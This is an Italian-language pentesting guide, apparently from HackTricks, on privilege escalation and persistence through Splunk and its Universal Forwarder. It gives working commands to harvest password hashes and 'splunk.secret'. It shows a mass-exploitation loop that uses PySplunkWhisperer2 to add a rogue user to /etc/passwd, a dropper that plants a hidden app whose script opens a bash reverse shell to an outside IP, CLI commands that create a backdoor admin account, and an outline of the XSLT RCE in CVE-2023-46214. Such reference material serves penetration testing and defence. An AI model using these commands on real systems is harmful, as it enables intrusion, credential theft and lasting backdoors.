# <span class="translation-source-anchor" id="splunk-lpe-and-persistence"></span>LPE e persistenza in Splunk

{{#include ../../banners/hacktricks-training.md}}

Se, durante la **ricognizione** di una macchina **internamente** o **esternamente** , trovi **Splunk in esecuzione** (di solito **8000** per l'interfaccia web e **8089** per l'API di gestione), spesso è possibile sfruttare credenziali valide per ottenere **l'esecuzione di codice** tramite l'installazione di app, input con script o azioni di gestione.<sup>[[1]](#references)[[5]](#references)[[6]](#references)[[10]](#references)</sup> Se Splunk è in esecuzione come **root**, spesso questo consente un'immediata **escalation dei privilegi**.<sup>[[1]](#references)</sup>

Se ti serve solo una panoramica generica della superficie di attacco remota, della ricognizione o del percorso RCE tramite caricamento di app, consulta:

{{#ref}}
../../network-services-pentesting/8089-splunkd.md
{{#endref}}

Se sei **già root** e il servizio Splunk non è in ascolto solo su localhost, puoi anche sottrarre **gli hash delle password di Splunk**, recuperare **i segreti cifrati**, oppure distribuire un'**app malevola** per mantenere la persistenza localmente o su più forwarder.<sup>[[7]](#references)[[8]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="interesting-local-files"></span>File locali di interesse

Quando ottieni accesso a un host che esegue Splunk o Splunk Universal Forwarder, questi sono solitamente i percorsi più interessanti:<sup>[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

```bash
export SPLUNK_HOME=/opt/splunk
[ -d /opt/splunkforwarder ] && export SPLUNK_HOME=/opt/splunkforwarder

find "$SPLUNK_HOME/etc" -maxdepth 4 \( -name passwd -o -name authentication.conf -o -name user-seed.conf -o -name inputs.conf -o -name app.conf -o -name serverclass.conf -o -name outputs.conf -o -name splunk.secret \) 2>/dev/null

grep -RniE 'pass4SymmKey|sslPassword|bindDNPassword|clear_password|token' "$SPLUNK_HOME/etc" 2>/dev/null
```

Artefatti importanti:

- **`$SPLUNK_HOME/etc/passwd`**: utenti Splunk locali e hash delle password.<sup>[[7]](#references)</sup>
- **`$SPLUNK_HOME/etc/auth/splunk.secret`**: chiave usata da Splunk per cifrare i segreti archiviati in diversi file `.conf`.<sup>[[8]](#references)</sup>
- **`$SPLUNK_HOME/etc/system/local/user-seed.conf`**: file iniziale per il bootstrap dell'amministratore; utile nelle immagini gold e per individuare errori di provisioning. Viene ignorato se `etc/passwd` esiste già.<sup>[[9]](#references)</sup>
- **`$SPLUNK_HOME/etc/apps/*/{default,local}/inputs.conf`**: qui vengono comunemente abilitati gli input con script.<sup>[[10]](#references)</sup>
- **`$SPLUNK_HOME/etc/deployment-apps/`** oppure **`$SPLUNK_HOME/etc/apps/`**: posizioni ideali per nascondere un'app persistente o verificare cosa viene già distribuito.<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="splunk-universal-forwarder-agent-exploit-summary"></span>Riepilogo dell'exploit dell'agente Splunk Universal Forwarder

Per ulteriori dettagli, consulta [https://eapolsniper.github.io/2020/08/14/Abusing-Splunk-Forwarders-For-RCE-And-Persistence/](https://eapolsniper.github.io/2020/08/14/Abusing-Splunk-Forwarders-For-RCE-And-Persistence/). Questo è solo un riepilogo.<sup>[[1]](#references)</sup>

**Panoramica dell'exploit:**
Un exploit che prende di mira Splunk Universal Forwarder (UF) consente agli aggressori in possesso della **password dell'agente** di eseguire codice arbitrario sui sistemi che eseguono l'agente, compromettendo potenzialmente gran parte dell'ambiente.<sup>[[1]](#references)</sup>

**Perché funziona:**

- Il servizio di gestione UF è comunemente esposto sulla porta **TCP 8089**.<sup>[[6]](#references)</sup>
- Gli aggressori possono autenticarsi all'API e ordinare al forwarder di installare un **bundle di app malevolo**.<sup>[[1]](#references)[[5]](#references)</sup>
- Lo stesso meccanismo può essere usato localmente per ottenere una **LPE** o da remoto per ottenere una **RCE**.<sup>[[5]](#references)</sup>
- Strumenti pubblici come **SplunkWhisperer2** creano automaticamente il bundle dell'app e possono adattare i payload ai sistemi Linux.<sup>[[5]](#references)</sup>

**Metodi comuni per recuperare la password:**

- Credenziali in chiaro in documentazione, script, condivisioni o automazione della distribuzione.<sup>[[1]](#references)</sup>
- Hash delle password in `$SPLUNK_HOME/etc/passwd`, seguiti dal cracking offline.<sup>[[1]](#references)[[7]](#references)</sup>
- Immagini di sistema o residui del provisioning, come `user-seed.conf`.<sup>[[1]](#references)[[9]](#references)</sup>

**Impatto:**

- Esecuzione di codice con privilegi SYSTEM/root su ogni host compromesso.<sup>[[1]](#references)</sup>
- Distribuzione di app persistenti, backdoor o ransomware.<sup>[[1]](#references)</sup>
- Disabilitazione o manomissione della telemetria prima dell'inoltro dei dati.<sup>[[1]](#references)</sup>

**Comando di esempio per lo sfruttamento:**

Il report originale mostra il seguente ciclo per inviare un payload a più forwarder.<sup>[[1]](#references)</sup>

```bash
for i in `cat ip.txt`; do python PySplunkWhisperer2_remote.py --host $i --port 8089 --username admin --password "12345678" --payload "echo 'attacker007:x:1003:1003::/home/:/bin/bash' >> /etc/passwd" --lhost 192.168.42.51;done
```

**Exploit pubblici utilizzabili:**

- [https://github.com/cnotin/SplunkWhisperer2/tree/master/PySplunkWhisperer2](https://github.com/cnotin/SplunkWhisperer2/tree/master/PySplunkWhisperer2)
- [https://www.exploit-db.com/exploits/46238](https://www.exploit-db.com/exploits/46238)
- [https://www.exploit-db.com/exploits/46487](https://www.exploit-db.com/exploits/46487)

## <span class="translation-source-anchor" id="persistence-via-scripted-inputs-or-malicious-apps"></span>Persistenza tramite input scriptati o app malevole

Se disponi dell'**accesso in scrittura al filesystem** come `root`/`splunk`, o di accesso autenticato per installare app, un meccanismo di persistenza molto affidabile consiste nel distribuire un'**app personalizzata** con un **input scriptato**.<sup>[[2]](#references)[[5]](#references)[[10]](#references)</sup> La documentazione di Splunk prevede che gli input scriptati risiedano in una directory dell'app e che vengano abilitati in `inputs.conf`.<sup>[[10]](#references)</sup>

Configurazione tipica:

```bash
/opt/splunk/etc/apps/.linux_audit/
├── bin/check.sh
└── default/inputs.conf
```

`inputs.conf` minimo:<sup>[[10]](#references)</sup>

```ini
[script://$SPLUNK_HOME/etc/apps/.linux_audit/bin/check.sh]
disabled = 0
interval = 60
sourcetype = auditd
```

Dropper Linux rapido (che usa la struttura dell'app documentata):<sup>[[10]](#references)</sup>

```bash
APP="$SPLUNK_HOME/etc/apps/.linux_audit"
mkdir -p "$APP/bin" "$APP/default"
printf '#!/bin/bash\nbash -c "bash -i >& /dev/tcp/10.10.14.7/4444 0>&1"\n' > "$APP/bin/check.sh"
printf '[script://$SPLUNK_HOME/etc/apps/.linux_audit/bin/check.sh]\ndisabled = 0\ninterval = 60\n' > "$APP/default/inputs.conf"
chmod +x "$APP/bin/check.sh"
"$SPLUNK_HOME/bin/splunk" restart
```

Notes:

- Lo stesso trucco funziona su **Universal Forwarder** , usando `/opt/splunkforwarder/etc/apps/`.<sup>[[2]](#references)[[10]](#references)</sup>
- Gli aggressori spesso si mimetizzano modificando un componente aggiuntivo legittimo, invece di creare un'app palesemente malevola.<sup>[[2]](#references)</sup>
- Su un **server di deployment**, inserire un'app malevola in `deployment-apps/` crea una **persistenza sull'intera flotta** , perché i forwarder interrogano il server, scaricano le app aggiornate e spesso si riavviano per applicarle.<sup>[[11]](#references)[[12]](#references)</sup>

## <span class="translation-source-anchor" id="credential-theft-and-admin-takeover"></span>Furto di credenziali e compromissione dell'amministratore

Se puoi leggere i file locali di Splunk, in genere ci sono due obiettivi validi: recuperare l'**accesso amministrativo a Splunk** e le **credenziali di servizio crittografate**.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="password-hashes-and-local-users"></span>Hash delle password e utenti locali

Splunk memorizza i dati di autenticazione locale in `etc/passwd`. A seconda della distribuzione, decifrare le password contenute in questo file può consentire di recuperare credenziali valide per l'interfaccia web e l'API di gestione.<sup>[[1]](#references)[[7]](#references)</sup>

Se disponi già di credenziali **admin** valide e Splunk usa il backend di autenticazione **nativo** , è possibile usare la CLI stessa per ottenere persistenza.<sup>[[13]](#references)</sup>

```bash
"$SPLUNK_HOME/bin/splunk" edit user admin -password 'Winter2026!' -auth admin:'OldPassword!'
"$SPLUNK_HOME/bin/splunk" add user svc_backup -password 'Winter2026!' -role admin -auth admin:'OldPassword!'
```

### <span class="translation-source-anchor" id="splunksecret-and-encrypted-values"></span>`splunk.secret` e valori cifrati

Splunk usa `etc/auth/splunk.secret` per proteggere i valori sensibili memorizzati in diversi file di configurazione. Se riesci a sottrarre sia il **segreto** sia i **file `.conf` pertinenti**, spesso puoi recuperare o riutilizzare:<sup>[[8]](#references)</sup>

- segreti condivisi tra forwarder e indexer, come `pass4SymmKey`
- password delle chiavi private TLS, come `sslPassword`
- credenziali di bind LDAP, come `bindDNPassword`

Questo può favorire il **movimento laterale** anche quando la password di amministratore di Splunk non è di per sé violabile.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="user-seedconf-abuse"></span>Abuso di `user-seed.conf`

`user-seed.conf` viene utilizzato solo al primo avvio o quando `etc/passwd` non esiste. Per questo è meno utile su un sistema già attivo, ma molto interessante in:<sup>[[9]](#references)</sup>

- modelli di installazione compromessi
- immagini di container
- flussi di provisioning automatizzati
- appliance in cui Splunk viene reinizializzato automaticamente

In questi casi, inserire un `HASHED_PASSWORD` generato con `splunk hash-passwd` consente di recuperare l'accesso amministrativo dopo una nuova distribuzione senza dare nell'occhio.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-splunk-queries"></span>Abuso delle query Splunk

Per ulteriori dettagli, consulta [https://blog.hrncirik.net/cve-2023-46214-analysis](https://blog.hrncirik.net/cve-2023-46214-analysis).<sup>[[3]](#references)[[4]](#references)</sup>

Una tecnica recente interessante consiste nell'abusare di **XSLT fornito dall'utente** nelle versioni vulnerabili di Splunk Enterprise per trasformare un account autenticato con privilegi limitati in un'esecuzione di comandi **del sistema operativo** come utente `splunk`.<sup>[[3]](#references)[[4]](#references)</sup>

Flusso generale:<sup>[[3]](#references)[[4]](#references)</sup>

1. Autenticati a Splunk.
2. Carica un file **XSL** dannoso tramite la funzionalità di anteprima/caricamento.
3. Fai in modo che Splunk generi i risultati della ricerca con il foglio di stile caricato dalla directory **dispatch** .
4. Usa il payload XSLT per scrivere un file o avviare l'esecuzione tramite la pipeline di ricerca di Splunk (ad esempio raggiungendo funzionalità interne come `runshellscript`).

Il principale vantaggio offensivo è che questo percorso consente l'**esecuzione di codice remota dopo l'autenticazione senza bisogno di caricare un'app**. Su Linux, di solito si ottiene l'accesso all'account **`splunk`** , comunque prezioso perché spesso tale utente è proprietario dell'albero dell'applicazione, può leggere i segreti e può installare app persistenti che restano anche dopo la perdita della shell.<sup>[[3]](#references)[[4]](#references)</sup>

Un percorso tipico usato durante lo sfruttamento è:<sup>[[4]](#references)</sup>

```text
/opt/splunk/var/run/splunk/dispatch/<sid>/shell.xsl
```

Se Splunk viene eseguito con privilegi eccessivi, oppure se l'utente `splunk` può accedere a script pericolosi, unità di servizio scrivibili o regole `sudo` errate, si crea una catena di **LPE** lineare.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Abusare dei forwarder Splunk per ottenere RCE e persistenza](https://eapolsniper.github.io/2020/08/14/Abusing-Splunk-Forwarders-For-RCE-And-Persistence/)
- [2] [Attenzione a TraitorWare: usare Splunk per la persistenza](https://www.huntress.com/blog/beware-of-traitorware-using-splunk-for-persistence)
- [3] [Avviso di sicurezza Splunk SVD-2023-1104 – RCE tramite iniezione XSLT (CVE-2023-46214)](https://advisory.splunk.com/advisories/SVD-2023-1104)
- [4] [Analisi di CVE-2023-46214: RCE tramite iniezione XSLT in Splunk](https://blog.hrncirik.net/cve-2023-46214-analysis)
- [5] [SplunkWhisperer2/PySplunkWhisperer2](https://github.com/cnotin/SplunkWhisperer2/tree/master/PySplunkWhisperer2)
- [6] [Modificare i valori predefiniti](https://help.splunk.com/en/splunk-enterprise/administer/admin-manual/10.2/start-splunk-enterprise-and-perform-initial-tasks/change-default-values)
- [7] [authentication.conf](https://help.splunk.com/en/splunk-enterprise/administer/admin-manual/10.4/configuration-file-reference/10.4.0-configuration-file-reference/authentication.conf)
- [8] [Distribuire password sicure su più server](https://help.splunk.com/en/splunk-enterprise/administer/manage-users-and-security/10.4/install-splunk-enterprise-securely/deploy-secure-passwords-across-multiple-servers)
- [9] [user-seed.conf](https://help.splunk.com/en/splunk-enterprise/administer/admin-manual/9.2/configuration-file-reference/9.2.6-configuration-file-reference/user-seed.conf)
- [10] [Configurare un input basato su script](https://help.splunk.com/en/splunk-enterprise/developing-views-and-apps-for-splunk-web/10.0/build-scripted-inputs/setting-up-a-scripted-input)
- [11] [Creare app di deployment](https://help.splunk.com/splunk-enterprise/administer/update-your-deployment/9.4/configure-the-deployment-system/create-deployment-apps)
- [12] [Come avvengono gli aggiornamenti del deployment](https://help.splunk.com/en/splunk-enterprise/administer/update-your-deployment/9.2/deployment-server-and-forwarder-management/how-deployment-updates-happen)
- [13] [Configurare gli utenti con la CLI](https://help.splunk.com/en/splunk-enterprise/administer/manage-users-and-security/9.4/perform-advanced-user-and-role-management-in-splunk-enterprise/configure-users-with-the-cli)

{{#include ../../banners/hacktricks-training.md}}
